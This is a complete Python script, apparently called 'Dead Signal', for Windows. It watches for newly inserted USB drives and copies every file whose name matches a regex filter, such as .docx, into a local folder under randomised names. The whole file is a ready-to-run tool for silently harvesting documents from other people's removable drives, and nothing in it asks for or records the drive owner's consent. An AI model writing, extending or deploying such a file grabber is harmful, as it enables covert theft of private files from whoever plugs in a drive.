import string
from ctypes import windll
import time
import os
import argparse
import re
import shutil
import pathlib
import uuid

def get_drives():
    drives = []
    bitmask = windll.kernel32.GetLogicalDrives()
    for letter in string.ascii_uppercase:
        if bitmask & 1:
            drives.append(letter)
        bitmask >>= 1
    return drives

def dump(drive: str, priority: str = ".*"):
    print(priority)
    new_dir = str(uuid.uuid4())
    dst = os.path.join(pathlib.Path(__file__).parent, "retrieved_data", new_dir)
    os.mkdir(dst)
    for root, dirs, files in os.walk(f"{drive}:\\"):
        for file in files:
            filepath = os.path.join(root, file)
            if re.search(priority, file, re.IGNORECASE):
                new_name = f"{os.urandom(2).hex()} {file}"
                print(new_name)
                shutil.copyfile(filepath, f"{dst}/{new_name}")

def main():
    # dump("E", ".*\\.docx")
    if not(os.path.exists("retrieved_data")):
        os.mkdir("retrieved_data")
    parser = argparse.ArgumentParser(
        description="Dead Signal - Automatically dumps files from USB drives when they are being inserted",
        epilog="Example: python dead_signal.py -p '.*\.docx'"
    )
    parser.add_argument(
        "-p", "--pattern",
        type=str,
        default=".*",
        help="Regex pattern to filter files (e.g., '.*\.(docx|pdf|txt)' for documents, default: all files)\nNotice: Highly recommended to specify!"
    )

    
    args = parser.parse_args()
    
    before = set(get_drives())
    while True:
        after = set(get_drives())
        drives = after - before
        delta = len(drives)

        if (delta):
            for drive in drives:
                if os.system("cd " + drive + ":") == 0:
                    newly_mounted = drive
                    print(f"There were {delta} drives added: {drives}. Newly mounted drive letter is {newly_mounted}")
                    dump(newly_mounted, args.pattern or ".*")
                    break
        before = after
        time.sleep(1)

if __name__ == '__main__':
    main()
